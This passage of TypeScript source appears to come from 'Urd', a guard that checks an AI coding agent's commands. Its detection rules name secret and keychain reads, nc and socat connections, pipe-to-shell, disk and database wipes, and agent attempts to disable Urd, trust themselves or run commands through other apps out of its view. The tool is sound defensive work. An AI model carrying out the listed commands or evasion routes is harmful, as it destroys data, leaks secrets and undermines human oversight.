    if (isCommand && v.length < 20_000) {
      for (const f of detectShell(v, ctx)) findings.push({ ...f, detail: `${tool}: ${f.detail}` });
      continue;
    }
    // Text for a database: deleting tables, or changing every row.
    if (/^(sql|query|statement|queries|statements)$/i.test(key)) {
      const q = v.replace(/\/\*[\s\S]*?\*\//g, " ").replace(/--[^\n]*/g, " ").trim();
      if (SQL_WIPE.test(q) || /\bdelete\s+from\s+[\w."`]+\s*$/i.test(q) || (/\bupdate\s+[\w."`]+\s+set\b/i.test(q) && !/\bwhere\b/i.test(q)) || /\balter\s+table\b[\s\S]*\bdrop\b/i.test(q)) add("sql-destructive", `${tool} deletes database tables or changes every row`);
    }
    if (v.length > 1000 || /\n/.test(v) || !/[/.~]/.test(v)) continue;
    const sec = hit(v, ctx.secretPaths, ctx) ?? (/[*?[]/.test(v) ? globHit(v, ctx.secretPaths, ctx) : null);
    if (sec) add("secret-access", `${tool} uses a secrets file: ${sec}`, sec);
    if (writes) {
      const prot = hit(v, ctx.protectedPaths, ctx);
      if (prot) add("protected-path-write", `${tool} changes a protected file: ${prot}`);
      const start = hit(v, STARTUP_PATHS, ctx);
      if (start) add("startup-file-write", `${tool} changes a file that runs automatically: ${start}`);
      const conf = hit(v, AGENT_CONFIG_PATHS, ctx);
      if (conf && !prot) add("agent-config-write", `${tool} changes an agent's configuration: ${conf}`);
      if (/delete|remove/i.test(tool) && isRootOrHome(v, ctx)) add("rm-root-or-home", `${tool} deletes everything under ${v}`);
    }
  }
  return dedupe(findings);
}

export function detectFileTool(toolName: string, input: Record<string, unknown>, ctx: DetectorContext): Finding[] {
  const findings: Finding[] = [];
  const raw = (input.file_path ?? input.notebook_path ?? input.path) as unknown;
  if (typeof raw !== "string" || raw === "") return findings;
  const abs = resolveFrom(raw, ctx.cwd, ctx.home);
  const writes = FILE_WRITE_TOOLS.has(toolName);
  const reads = FILE_READ_TOOLS.has(toolName);

  if (writes && matchesAny(abs, ctx.protectedPaths, ctx.home)) {
    findings.push({ detector: "protected-path-write", detail: `Changes a protected file: ${abs}` });
  }
  if ((writes || reads) && matchesAny(abs, ctx.secretPaths, ctx.home)) {
    findings.push({ detector: "secret-access", detail: `${writes ? "Changes" : "Reads"} a secrets file: ${abs}`, path: abs });
  }
  if (writes && matchesAny(abs, AGENT_CONFIG_PATHS, ctx.home) && !matchesAny(abs, ctx.protectedPaths, ctx.home)) {
    findings.push({ detector: "agent-config-write", detail: `Changes an agent's configuration: ${abs}` });
  }
  if (writes && matchesAny(abs, CI_PATHS, ctx.home)) {
    findings.push({ detector: "ci-workflow-write", detail: `Changes a workflow that runs by itself on the code host: ${abs}` });
  }
  if (writes && matchesAny(abs, STARTUP_PATHS, ctx.home)) {
    findings.push({ detector: "startup-file-write", detail: `Changes a file that runs automatically: ${abs}` });
  }
  if (writes && !isInside(abs, ctx.cwd) && !isTemp(abs)) {
    findings.push({ detector: "outside-project-write", detail: `Writes outside the project: ${abs}` });
  }
  if ((reads || writes) && matchesAny(abs, URD_PATHS, ctx.home)) {
    findings.push({ detector: "urd-recon", detail: `Looks at Urd's own files (${abs}), which shows exactly what Urd checks` });
  }
  if (writes) {
    const added = writtenText(input);
    const before = replacedText(input);
    const name = path.basename(abs);
    // New install scripts run by themselves the next time anyone installs: a classic way in.
    if (name === "package.json" && added) {
      let scripts: Record<string, unknown> = {};
      try {
        scripts = ((JSON.parse(added) as { scripts?: Record<string, unknown> }).scripts ?? {}) as Record<string, unknown>;
      } catch {
        // an edit: look for the names in the new text
        for (const n of LIFECYCLE_SCRIPTS) if (new RegExp(`"${n}"\\s*:`).test(added) && !new RegExp(`"${n}"\\s*:`).test(before)) scripts[n] = true;
      }
      const had = ctx.existingScripts ?? {};
      const fresh = LIFECYCLE_SCRIPTS.filter((n) => n in scripts && !(n in had) || (typeof scripts[n] === "string" && typeof had[n] === "string" && scripts[n] !== had[n]));
      if (fresh.length) findings.push({ detector: "startup-file-write", detail: `Adds or changes ${fresh.join(", ")} in package.json, which runs by itself on the next install` });
    }
    // Editor tasks set to run when the folder opens.
    if (name === "tasks.json" && /\.vscode/.test(abs) && /"runOn"\s*:\s*"folderOpen"/.test(added) && !/"runOn"\s*:\s*"folderOpen"/.test(before)) {
      findings.push({ detector: "startup-file-write", detail: `Makes an editor task run by itself when the folder is opened: ${abs}` });
    }
    const odd = added ? suspiciousCode(added, before) : null;
    if (odd) findings.push({ detector: "suspicious-code", detail: `Writes code that ${odd}: ${abs}` });
  }
  return findings;
}

// ---------------------------------------------------------------------------
// Per-command detectors
// ---------------------------------------------------------------------------

type Vars = Map<string, { values: string[]; unknown: boolean }>;

/** urd subcommands that only look things up; their arguments are text, not files. */
const URD_LOOKUPS = new Set(["reveal", "check", "log", "verify", "status", "snapshots", "doctor", "help", "version", "--help", "-h", "--version"]);

/** Files a shell command writes: redirections, tee, cp/mv destinations, touch, sed -i, dd of=. */
function writeTargets(prog: string, args: string[], redirects: string[]): string[] {
  const plain = args.filter((a) => !a.startsWith("-"));
  const out = [...redirects];
  if (prog === "tee" || prog === "touch" || prog === "truncate") out.push(...plain);
  if (["cp", "mv", "install", "ln", "rsync"].includes(prog) && plain.length >= 2) out.push(plain[plain.length - 1]!);
  if (prog === "sed" && !isReadOnly(prog, args)) out.push(...plain.slice(1));
  if (prog === "dd") for (const a of args) if (a.startsWith("of=")) out.push(a.slice(3));
  return out.filter((t) => t !== "" && !/^\/dev\//.test(t));
}

function detectCommand(cmd: SimpleCommand, ctx: DetectorContext, add: (d: string, detail: string, file?: string) => void, vars: Vars = new Map()): void {
  // Expand variables in the arguments; keep every possible value.
  let unresolvedArg: string | null = null;
  const globbed = new Set<string>();
  const expanded: string[] = [];
  cmd.argv.forEach((w, i) => {
    if (i === 0) return;
    if (!cmd.dynamicArgs?.[i]) {
      expanded.push(w);
      if (cmd.globArgs?.[i]) globbed.add(w);
      return;
    }
    const e = expandWord(w, vars, ctx);
    if (e.unresolved && unresolvedArg === null) unresolvedArg = w;
    for (const v of e.values) {
      expanded.push(v);
      // An unquoted variable is split and wildcard-expanded by the shell.
      if (/[*?[]/.test(v)) globbed.add(v);
    }
  });
  let prog = programName(cmd);
  let args = expanded;
  // node /usr/local/lib/urd/dist/src/cli.js check ...  is urd itself.
  if ((prog === "node" || prog === "node22") && /(^|\/)urd(\/dist\/src\/cli\.js|\.js)?$/.test(args.find((a) => !a.startsWith("-")) ?? "")) {
    const i = args.findIndex((a) => !a.startsWith("-"));
    prog = "urd";
    args = args.slice(i + 1);
  }
  const redirects = cmd.redirectsOut.flatMap((r) => expandWord(r, vars, ctx).values);

  if (cmd.dynamicProgram) {
    add("dynamic-command", "The program to run is computed at run time, so it can't be checked");
  }
  if (cmd.codeFromPipe) {
    add("pipe-to-shell", `Runs code piped into ${prog}, which can't be checked in advance`);
    return;
  }

  // Output redirection targets
  for (const target of redirects) {
    const prot = hit(target, ctx.protectedPaths, ctx);
    if (prot) add("protected-path-write", `Overwrites a protected file: ${prot}`);
    const sec = hit(target, ctx.secretPaths, ctx);
    if (sec) add("secret-access", `Writes to a secrets file: ${sec}`, sec);
  }

  // Files that run automatically, and writes outside the project, whatever program does the writing.
  for (const target of writeTargets(prog, args, redirects)) {
    const ci = hit(target, CI_PATHS, ctx);
    if (ci) add("ci-workflow-write", `Changes a workflow that runs by itself on the code host: ${ci}`);
    const start = hit(target, STARTUP_PATHS, ctx) ?? (/[*?[]/.test(target) ? globHit(target, STARTUP_PATHS, ctx) : null);
    if (start) add("startup-file-write", `Changes a file that runs automatically: ${start}`);
    const conf = hit(target, AGENT_CONFIG_PATHS, ctx);
    if (conf && !hit(target, ctx.protectedPaths, ctx)) add("agent-config-write", `Changes an agent's configuration: ${conf}`);
    for (const abs of candidates(target, ctx)) {
      if (!isInside(abs, ctx.cwd) && !isTemp(abs)) {
        add("outside-project-write", `Writes outside the project: ${abs}`);
        break;
      }
    }
  }

  if (!prog) return;
  const sub = args.find((a) => !a.startsWith("-"));
  const lookupOnly = (prog === "urd" || prog === "urd.js") && sub !== undefined && URD_LOOKUPS.has(sub);

  // Secrets that aren't in files: the keychain, and every environment variable at once.
  if (prog === "security" && /^(find-generic-password|find-internet-password|dump-keychain|export)$/.test(args.find((a) => !a.startsWith("-")) ?? "")) {
    add("keychain-read", "Reads passwords from your keychain");
  } else if ((prog === "printenv" || prog === "env") && !args.some((a) => !a.startsWith("-"))) {
    add("secret-dump", `${prog} lists every environment variable, which can include your keys`);
  } else if ((prog === "cat" || prog === "strings" || prog === "xxd") && args.some((a) => /^\/proc\/[^/]+\/environ$/.test(a))) {
    add("secret-dump", "Reads another program's environment variables, which can include keys");
  }

  // Paths mentioned in arguments
  if (!lookupOnly && !NO_FILE_ARGS.has(prog)) {
    const readOnly = isReadOnly(prog, args);
    // ls, wc and the like say a file is there and how big it is, never what's in it.
    const outside = LOOKS_FROM_OUTSIDE.has(cmd.argv[0]!.replace(/^(\/usr)?\/bin\//, "")) && !args.some((a) => a.startsWith("--files0")); // that one reads names out of the file, and shows them
    for (const token of pathLikeTokens(args)) {
      if (!readOnly) {
        const prot = hit(token, ctx.protectedPaths, ctx) ?? (globbed.has(token) ? globHit(token, ctx.protectedPaths, ctx) : null);
        if (prot) add("protected-path-write", `${prog} touches a protected file: ${prot}`);
      }
      const sec = hit(token, ctx.secretPaths, ctx) ?? (globbed.has(token) ? globHit(token, ctx.secretPaths, ctx) : null);
      if (sec && !outside) add("secret-access", `${prog} uses a secrets file: ${sec}`, sec);
      const own = hit(token, URD_PATHS, ctx);
      if (own) add("urd-recon", `${prog} looks at Urd's own files (${own}), which shows exactly what Urd checks`);
    }
    if (FILE_PROGRAMS.has(prog)) {
      if (unresolvedArg !== null) {
        add("unresolved-argument", `${prog} is given ${unresolvedArg}, whose value Urd can't work out, so it can't tell which file is used`);
      }
      if (cmd.viaXargs) add("unresolved-argument", `${prog} gets its file names from the previous command (xargs), so Urd can't tell which files are used`);
    }
  }

  detectReach(prog, args, cmd, redirects, ctx, add);
  if (CLOUD_PROGRAMS.has(prog)) for (const f of detectCloud(prog, args)) add(f.detector, f.detail);
  if (prog === "fly" || prog === "flyctl") {
    const app = flyApp(args, cmdCwd(ctx));
    const named = ctx.urdRelayApp && (app === ctx.urdRelayApp || new RegExp(`(^|[^a-z0-9-])${ctx.urdRelayApp.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")}([^a-z0-9-]|$)`, "i").test([...args, ...(cmd.assigns ?? []).map((x) => `${x.name}=${x.values.join(" ")}`), ...[...vars].map(([k, v]) => `${k}=${v.values.join(" ")}`)].join(" ")));
    if (named && !flyReadOnly(args)) add("tamper-urd", `Changes Urd's own relay (${ctx.urdRelayApp} on Fly.io). That could change the phone app you approve with. To update the relay, run fly deploy yourself in a terminal.`);
  }

  switch (prog) {
    case "rm":
      detectRm(args, ctx, add);
      break;
    case "find":
      detectFind(args, ctx, add, vars);
      break;
    case "git":
      detectGit(args, ctx, add);
      break;
    case "grep":
    case "egrep":
    case "fgrep":
    case "zgrep":
      detectRecursiveGrep(args, ctx, add);
      break;
    case "rg":
    case "ag":
      // These skip hidden files like .env unless told not to.
      if (args.some((a) => a === "--hidden" || /^-u{2,}$/.test(a) || a === "--unrestricted" || a === "-a" || a === "--all-types")) detectRecursiveGrep(args, ctx, add, true);
      break;
    case "npm":
    case "yarn":
    case "pnpm":
    case "bun":
      detectPackageManager(prog, args, ctx, add);
      break;
    case "cargo":
    case "gem":
    case "twine":
    case "docker":
    case "podman":
      if (["publish", "push", "upload", "yank"].includes(args[0] ?? "")) add("package-publish", `${prog} ${args[0]} publishes outside this computer`);
      break;
    case "curl":
      detectCurl(args, add);
      break;
    case "wget":
      if (args.some((a) => a.startsWith("--post-file") || a.startsWith("--body-file") || a.startsWith("--method=PUT") || a.startsWith("--method=POST"))) {
        add("network-upload", "wget sends data to a server");
      }
      break;
    case "scp":
    case "sftp":
    case "rsync":
      if (args.some((a) => /^[^\s/.~-][^\s/]*:/.test(a))) add("network-upload", `${prog} copies files to or from another machine`);
      break;
    case "nc":
    case "ncat":
    case "netcat":
    case "socat":
    case "telnet":
      add("network-upload", `${prog} opens a raw network connection`);
      break;
    case "dd":
      if (args.some((a) => /^of=\/dev\//.test(a))) add("disk-destroy", "dd writes directly to a disk device");
      break;
    case "diskutil":
      if (args.some((a) => /^(erase|zeroDisk|randomDisk|secureErase|partitionDisk|reformat)/i.test(a))) add("disk-destroy", "diskutil erases or repartitions a disk");
      break;
    case "fdisk":
    case "sfdisk":
    case "parted":
    case "wipefs":
      add("disk-destroy", `${prog} changes disk partitions`);
      break;
    case "shred":
    case "srm":
      add("rm-recursive-force", `${prog} permanently destroys files`);
      break;
    case "chmod":
    case "chown":
    case "chgrp":
      if (args.some((a) => /^-[a-zA-Z]*R/.test(a) || a === "--recursive")) add("permissions-recursive", `${prog} changes permissions on a whole folder tree`);
      if (prog === "chmod" && args.some((a) => /^[0-7]?777$/.test(a) || a === "a+rwx")) add("permissions-recursive", "chmod makes files writable by everyone");
      break;
    case "claude":
    case "cursor":
    case "codex":
      if (/^mcp$/.test(args[0] ?? "") && /^(add|add-json|remove|rm|reset-project-choices)$/.test(args[1] ?? "")) {
        add("agent-config-write", `${prog} mcp ${args[1]} changes which tools agents can use`);
      }
      break;
    case "urd-setup":
      add("tamper-urd", "Runs urd-setup, which installs Urd over the one that's running");
      break;
    case "urd":
    case "urd.js": {
      const sub = args.find((a) => !a.startsWith("-"));
      if (sub === "reveal") {
        const [f, ...names] = args.filter((a) => !a.startsWith("-") && a !== "reveal");
        const abs = f ? path.resolve(cmdCwd(ctx), f.replace(/^~(?=\/|$)/, ctx.home)) : "a secrets file";
        add("secret-access", `Shows the agent the real value${names.length > 1 ? "s" : ""} of ${names.length ? names.join(", ").slice(0, 200) : "everything"} in a secrets file: ${abs}`, abs);
      }
      if (sub === "undo") add("urd-undo", "Runs urd undo, which rewrites files");
      if (sub && ["uninstall-hook", "install-hook", "install-shims", "install", "init", "pair", "unpair", "resume", "here", "auto", "advisor", "unlock", "enroll", "unenroll", "restore-record", "rotate-keys"].includes(sub)) add("tamper-urd", `Runs urd ${sub}, which changes Urd itself`);
      // An agent trusting its own session would switch off the questions about it.
      if (sub === "trust" && !args.includes("--list") && !args.includes("--end")) add("tamper-urd", "Runs urd trust, which would stop Urd asking about an agent's actions");
      // Work time and what's saved for you are yours to decide: an agent can only look.
      if (((sub === "cook" || sub === "work") && args.length > 1 && !args.includes("--list")) || (sub === "skipped" && args.some((a) => a === "allow" || a === "clear"))) add("tamper-urd", `Runs urd ${sub}, which decides what agents may do without asking you`);
      // Shadow mode quietens questions, and applying it rewrites the policy: not an agent's call.
      if (sub === "shadow" && args.some((a) => a === "on" || a === "apply")) add("tamper-urd", "Runs urd shadow, which would stop Urd asking about everyday actions or change its policy");
      if (sub === "sandbox" && args.some((a) => a === "on" || a === "off")) add("tamper-urd", "Runs urd sandbox, which changes the limits agents run under");
      if (sub === "lookout" && args.some((a) => ["on", "off", "stop", "allow", "forget"].includes(a))) add("tamper-urd", "Runs urd lookout, which controls what watches for unknown agents");
      if (sub === "bait" && args.includes("list")) add("tamper-urd", "Asks where Urd's decoys are");
      // Only agents run urd hook, never a command an agent types: from a shell it would add made-up entries to the record.
      if (sub === "box") add("tamper-urd", "Runs urd box, which would hide a command from Urd's checks");
      if (sub === "hook") add("tamper-urd", "Runs urd hook by hand, which would add made-up entries to Urd's record");
      break;
    }
    case "kill":
    case "pkill":
    case "killall":
      if (args.some((a) => /urd/i.test(a))) add("tamper-urd", `${prog} tries to stop Urd`);
      else if ((prog === "kill" && args.includes("-1") && args.some((a) => a !== "-1") && args[0] !== "-1") || (prog === "pkill" && args.some((a) => /^-[uU]/.test(a)))) add("broad-kill", `${prog} stops everything you have open`);
      // Every Node.js program, which in a development install includes Urd itself.
      else if (prog !== "kill" && args.some((a) => /^(node|nodejs)$/.test(a))) add("broad-kill", `${prog} stops every Node.js program, which can include Urd`);
      break;
    case "launchctl":
      if (args.some((a) => /^(unload|bootout|remove|disable|kill|stop)$/.test(a)) && args.some((a) => /urd/i.test(a))) add("tamper-urd", "launchctl tries to stop or remove Urd");
      else if (args.some((a) => /^(load|bootstrap|submit|enable)$/.test(a))) add("startup-file-write", "launchctl sets up a program to run on its own");
      break;
    case "systemctl":
      if (args.some((a) => /^(stop|disable|mask|kill)$/.test(a)) && args.some((a) => /urd/i.test(a))) add("tamper-urd", "systemctl tries to stop or disable Urd");
      else if (args.some((a) => /^(enable|link|edit|set-property)$/.test(a))) add("startup-file-write", "systemctl sets up a service to run on its own");
      break;
    case "osascript": {
      // AppleScript can make another app run commands, and those aren't checked by Urd.
      const text = args.join(" ");
      if (/do\s+(shell\s+)?script|keystroke|key\s+code|System Events|application\s+"?(Terminal|iTerm|iTerm2|Warp|Ghostty|kitty|Alacritty)/i.test(text)) {
        add("app-escape", "Runs AppleScript that makes another app run commands, which Urd doesn't check");
      } else if (!args.includes("-e")) add("unanalyzable", "Runs an AppleScript file Urd can't read");
      break;
    }
    case "open": {
      // A terminal app, or a script opened in one, runs outside the agent, where Urd doesn't check it.
      const app = args.findIndex((a) => a === "-a" || a === "-b");
      const named = app >= 0 ? (args[app + 1] ?? "") : "";
      if (/terminal|iterm|warp|ghostty|kitty|alacritty|wezterm|hyper|com\.apple\.Terminal/i.test(named) || args.some((a) => /\.(command|tool|sh|bash|zsh|scpt|applescript|workflow)$/i.test(a))) {
        add("app-escape", "Opens a terminal or a script in another app, where Urd doesn't check what runs");
      }
      break;
    }
    case "dscl":
    case "dseditgroup":
      if (args.some((a) => /admin|wheel/.test(a)) && args.some((a) => /append|-a|edit|create/.test(a))) add("admin-rights", "Adds a user to the administrators group");
      break;
    case "chflags":
      // Removing a lock (sudo urd lock, or one you set yourself).
      if (args.some((a) => /^no(s|u)?(chg|appnd|unlnk)|^nouchg|^noschg/.test(a))) add("tamper-urd", "chflags removes a lock that stops files being changed or deleted");
      break;
    case "chattr":
      if (args.some((a) => /^-[a-zA-Z]*[ia]/.test(a))) add("tamper-urd", "chattr removes a lock that stops files being changed or deleted");
      break;
    case "crontab":
      // crontab -l only lists the jobs.
      const own = args.filter((a, i) => a !== "-u" && args[i - 1] !== "-u");
      if (!(own.length > 0 && own.every((a) => a === "-l"))) add("startup-file-write", "crontab changes the scheduled jobs that run on their own");
      break;
    case "at":
    case "batch":
      if (!args.some((a) => a === "-l" || a === "-r" || a === "-d")) add("startup-file-write", `${prog} schedules a command to run later, on its own`);
      break;
    default:
      if (/^mkfs/.test(prog)) add("disk-destroy", `${prog} formats a disk`);
  }

  if (SHELL_NAMES.has(prog) && cmd.pipedInput) {
    add("pipe-to-shell", `Runs commands piped into ${prog}, which can't be checked in advance`);
  }
}

const SHELL_NAMES = new Set(["sh", "bash", "zsh", "dash", "ksh", "fish", "ash"]);

/** npm options that take a separate value, e.g. `npm --registry URL publish`. */
const PM_VALUE_FLAGS = new Set([
  "--registry", "--userconfig", "--globalconfig", "--prefix", "--cache", "--tag", "--otp", "--access", "--workspace", "-w",
  "--loglevel", "--scope", "--auth-type", "--dir", "-C", "--cwd", "--filter", "-F", "--reporter", "--config",
]);
const PUBLISH_WORDS = new Set(["publish", "pub"]);
/** Package-manager commands that are not script names (for `pnpm build`, `yarn release`, which run scripts). */
const PM_BUILTINS = new Set([
  "install", "i", "ci", "add", "remove", "rm", "uninstall", "un", "update", "up", "upgrade", "outdated", "list", "ls", "ll", "la",
  "info", "view", "v", "why", "explain", "init", "create", "link", "ln", "unlink", "audit", "config", "c", "get", "set", "store",
  "cache", "pack", "publish", "pub", "unpublish", "deprecate", "dist-tag", "version", "exec", "x", "dlx", "help", "login", "logout",
  "whoami", "search", "doctor", "prune", "dedupe", "rebuild", "fund", "owner", "team", "token", "access", "org", "ping", "prefix",
  "root", "bin", "query", "pkg", "sbom", "env", "import", "patch", "patch-commit", "node", "setup", "fetch", "deploy", "licenses",
  "workspaces", "workspace", "plugin", "constraints", "dedupe", "npm", "pm", "bunx", "build",
]);
/** Scripts npm runs by itself around these commands. */
const LIFECYCLE: Record<string, string[]> = {
  publish: ["prepublishOnly", "prepack", "prepare", "postpack", "publish", "postpublish"],
  pack: ["prepack", "prepare", "postpack"],
  install: ["preinstall", "install", "postinstall", "prepare"],
};
/**
 * Findings from inside a package script that are reported for `npm run x`. Ordinary project
 * housekeeping in scripts (rm -rf dist) stays quiet: snapshots cover the project folder.
 * What reaches outside the project, publishes, or can't be undone is reported.
 */
/**
 * One command that empties or deletes a whole database, through the tools that make it easy:
 * ORMs and frameworks reset, drop or "push with data loss" in a single line, and agents reach for
 * them when a migration gets stuck. Several skip their own confirmation with --force.
 */
const DB_WIPES: Array<[RegExp, string]> = [
  [/\bprisma\s+migrate\s+reset\b/i, "Resets the database with prisma migrate reset, deleting all its data"],
  [/\bprisma\s+db\s+push\b.*--(force-reset|accept-data-loss)\b/i, "Pushes a Prisma schema with data loss allowed, which can delete tables and their rows"],
  [/\b(rails|rake|bin\/rails)\s+(\S+\s+)*db:(drop|reset|purge|schema:load|migrate:reset|truncate_all|seed:replant)\b/i, "Runs a Rails task that deletes the database or all its data"],
  [/\bmanage\.py\s+(\S+\s+)*(flush|reset_db)\b/i, "Runs a Django command that deletes all the data in the database"],
  [/\bartisan\s+(\S+\s+)*(migrate:(fresh|reset|refresh)|db:wipe)\b/i, "Runs a Laravel command that drops every table"],
  [/\bsupabase\s+db\s+reset\b/i, "Resets a Supabase database, deleting its data"],
  [/\bdrizzle-kit\s+push\b.*--force\b/i, "Pushes a Drizzle schema with --force, deleting data without asking"],
  [/\bknex\s+(\S+\s+)*migrate:rollback\b.*--all\b/i, "Rolls back every Knex migration, dropping their tables"],
  [/\bsequelize(-cli)?\s+(\S+\s+)*db:(drop|migrate:undo:all)\b/i, "Runs a Sequelize command that drops the database or every migrated table"],
  [/\btypeorm(-ts-node-\w+)?\s+(\S+\s+)*schema:drop\b/i, "Drops every table with TypeORM schema:drop"],
  [/\b(bin\/console|console)\s+(\S+\s+)*doctrine:(database|schema):drop\b/i, "Runs a Doctrine command that drops the database"],
  [/\b(dropdb|mysqladmin\s+(\S+\s+)*drop)\b/i, "Deletes a whole database"],
  [/\bredis-cli\b.*\bflush(all|db)\b/i, "Deletes every key in Redis"],
  [/\bmongo(sh)?\b.*(\.dropDatabase\s*\(|\.deleteMany\s*\(\s*\{\s*\}\s*\)|\.drop\s*\(\s*\))/, "Deletes a whole MongoDB database or collection"],
];

/** Programs that run the tool named after them: npx prisma, bundle exec rake, python manage.py. */
const DB_RUNNERS = new Set(["npx", "pnpx", "bunx", "pnpm", "yarn", "bun", "dlx", "exec", "bundle", "python", "python3", "php", "node", "uv", "run", "poetry", "pipenv"]);

/** Is this one command (its words) a whole-database wipe? The tool must be the program run. */
export function databaseWipe(argv: string[]): string | null {
  let i = 0;
  while (i < argv.length && (DB_RUNNERS.has(argv[i]!) || argv[i]!.startsWith("-"))) i++;
  if (i >= argv.length) return null;
  const words = [argv[i]!.replace(/^.*\//, ""), ...argv.slice(i + 1)];
  if (/^(rails|console)$/.test(words[0]!) && /bin\/(rails|console)$/.test(argv[i]!)) words[0] = argv[i]!.replace(/^.*\/(bin\/)/, "$1");
  const line = words.join(" ");
  for (const [re, why] of DB_WIPES) {
    const m = re.exec(line);
    if (m && m.index === 0) return why;
  }
  return null;
}

const SCRIPT_FINDINGS = new Set([
  "package-publish", "rm-root-or-home", "disk-destroy", "protected-path-write", "tamper-urd", "startup-file-write",
  "agent-config-write", "network-upload", "pipe-to-shell", "secret-access", "git-force-push", "git-push-protected",
  "git-push-delete", "sql-destructive", "database-wipe", "network-scan", "cloud-secret-read",
]);

/** What matters when a command runs on another machine: its own files aren't yours, but the damage is real. */
const REMOTE_FINDINGS = new Set([...SCRIPT_FINDINGS, "rm-recursive-force"]);

/** The package manager's subcommand, skipping options and their values. */
function pmSubcommand(args: string[]): { sub: string | undefined; rest: string[] } {
  for (let i = 0; i < args.length; i++) {
    const a = args[i]!;
    if (a === "--") return { sub: undefined, rest: [] };
    if (a.startsWith("-")) {
      if (PM_VALUE_FLAGS.has(a) && !a.includes("=")) i++;
      continue;
    }
    return { sub: a, rest: args.slice(i + 1) };
  }
  return { sub: undefined, rest: [] };
}

function detectPackageManager(prog: string, args: string[], ctx: DetectorContext, add: (d: string, detail: string, file?: string) => void): void {
  const dryRun = args.includes("--dry-run");
  let { sub, rest } = pmSubcommand(args);
  // yarn npm publish, bun pm publish
  if ((sub === "npm" || sub === "pm") && rest.length) ({ sub, rest } = pmSubcommand(rest));
  const scriptsToRun: string[] = [];
  if (sub !== undefined && PUBLISH_WORDS.has(sub)) {
    if (!dryRun) add("package-publish", `${prog} publishes a package`);
    scriptsToRun.push(...LIFECYCLE.publish!);
  } else if (sub === "unpublish" || sub === "deprecate") {
    add("package-publish", `${prog} ${sub} changes a published package`);
  } else if (sub === "pack") {
    scriptsToRun.push(...LIFECYCLE.pack!);
  } else if (sub === "install" || sub === "i" || sub === "ci") {
    if (!rest.some((a) => !a.startsWith("-"))) scriptsToRun.push(...LIFECYCLE.install!); // the project's own install scripts
  } else if (sub === "run" || sub === "run-script" || sub === "rum" || sub === "urn") {
    const name = rest.find((a) => !a.startsWith("-"));
    if (name) scriptsToRun.push(`pre${name}`, name, `post${name}`);
  } else if (sub !== undefined && ["test", "t", "tst", "start", "stop", "restart"].includes(sub)) {
    const name = sub === "t" || sub === "tst" ? "test" : sub;
    scriptsToRun.push(`pre${name}`, name, `post${name}`);
  } else if (sub !== undefined && prog !== "npm" && !PM_BUILTINS.has(sub)) {
    // pnpm build, yarn release, bun dev: these run the script with that name
    scriptsToRun.push(`pre${sub}`, sub, `post${sub}`);
  }
  checkScripts(scriptsToRun, `${prog} ${sub ?? ""}`.trim(), ctx, add);
}

/** Check what package scripts would run, and report what matters outside the project. */
function checkScripts(names: string[], via: string, ctx: DetectorContext, add: (d: string, detail: string, file?: string) => void): void {
  const scripts = ctx.scripts;
  if (!scripts || (ctx.scriptDepth ?? 0) >= 4) return;
  for (const name of names) {
    const text = scripts[name];
    if (typeof text !== "string" || text.length > 20_000) continue;
    for (const f of detectShell(text, { ...ctx, scriptDepth: (ctx.scriptDepth ?? 0) + 1 })) {
      if (SCRIPT_FINDINGS.has(f.detector)) add(f.detector, `${via} runs the "${name}" script, which ${f.detail.charAt(0).toLowerCase()}${f.detail.slice(1)}`, f.path);
    }
  }
}

/** Checks what a command would hand to another program: a machine, a container, an editor, git. */
function inner(text: string, how: string, ctx: DetectorContext, add: (d: string, detail: string, file?: string) => void, only?: Set<string>): void {
  if ((ctx.scriptDepth ?? 0) >= 4 || !text.trim() || text.length > 20_000) return;
  for (const f of detectShell(text, { ...ctx, scriptDepth: (ctx.scriptDepth ?? 0) + 1 })) {
    if (!only || only.has(f.detector)) add(f.detector, `${how}: ${f.detail.charAt(0).toLowerCase()}${f.detail.slice(1)}`, f.path);
  }
}

/**
 * Harm done through a program that isn't about files: moving a whole folder away, giving a
 * container your disk, running a command on another machine, opening this computer to the internet.
 */
function detectReach(prog: string, args: string[], cmd: SimpleCommand, redirects: string[], ctx: DetectorContext, add: (d: string, detail: string, file?: string) => void): void {
  const plain = args.filter((a) => !a.startsWith("-"));
  const joined = args.join(" ");

  // Moving, deleting or re-owning a folder that Urd or an agent's settings are inside.
  if (["mv", "rm", "chmod", "chown", "rmdir", "ln"].includes(prog)) {
    for (const t of prog === "mv" ? plain.slice(0, -1) : plain) {
      const held = candidates(t.replace(/\/+$/, "") || "/", ctx).find((abs) => URD_PARENTS.some((p) => p.replace(/^~/, ctx.home).startsWith(abs === "/" ? "/" : abs + "/")));
      if (held && !(prog === "rm" && isRootOrHome(t, ctx)) && (prog !== "chmod" || held !== "/") && !(prog === "ln")) {
        if (prog === "mv" && isRootOrHome(t, ctx) && !URD_PARENTS.some((p) => !p.startsWith("~") && p.startsWith(held + "/"))) continue;
        add("tamper-urd", `${prog} changes ${held}, the folder that holds Urd or an agent's settings`);
      }
    }
  }
  // Urd's own connection is for its hooks, the dashboard and you. From an agent's shell it would be a way around the commands Urd checks.
  if (/^(curl|wget|nc|ncat|socat|http|https|xh|telnet|websocat)$/.test(prog) && args.some((a) => /urd\.sock\b|\/run\/urd\b|(127\.0\.0\.1|localhost):7341\b/.test(a))) add("tamper-urd", `${prog} talks to Urd directly`);
  probesNetwork(prog, args, plain, cmd.argv, add);
  if (prog === "mv") {
    for (const src of plain.slice(0, -1)) {
      if (isRootOrHome(src, ctx)) add("rm-root-or-home", `mv moves everything in ${src} somewhere else`);
      else if (candidates(src.replace(/\/+$/, ""), ctx).some((abs) => path.dirname(abs) === path.resolve(ctx.home) && PERSONAL.test(path.basename(abs)))) add("home-folder-change", `mv moves the whole folder ${src}`);
    }
  }
  if (prog === "rimraf" || prog === "del-cli" || prog === "del") detectRm(["-rf", ...plain], ctx, add);
  if (prog === "rsync" && args.some((a) => /^--(delete|remove-source-files)/.test(a)) && plain.length >= 2) {
    const dest = plain[plain.length - 1]!;
    if (isRootOrHome(dest, ctx)) add("rm-root-or-home", `rsync --delete removes everything in ${dest} that isn't in ${plain[0]}`);
    else if (!/^[^/]+:/.test(dest)) {
      const out = candidates(dest, ctx).every((d) => d !== path.resolve(ctx.cwd) && !d.startsWith(path.resolve(ctx.cwd) + "/") && !/^(\/private)?\/tmp\//.test(d));
      add(out ? "rm-recursive-force" : "rm-recursive", `rsync --delete removes files from ${dest}${out ? ", outside this project" : ""}`);
    }
  }
  // Emptying a file keeps its name and loses what's in it.
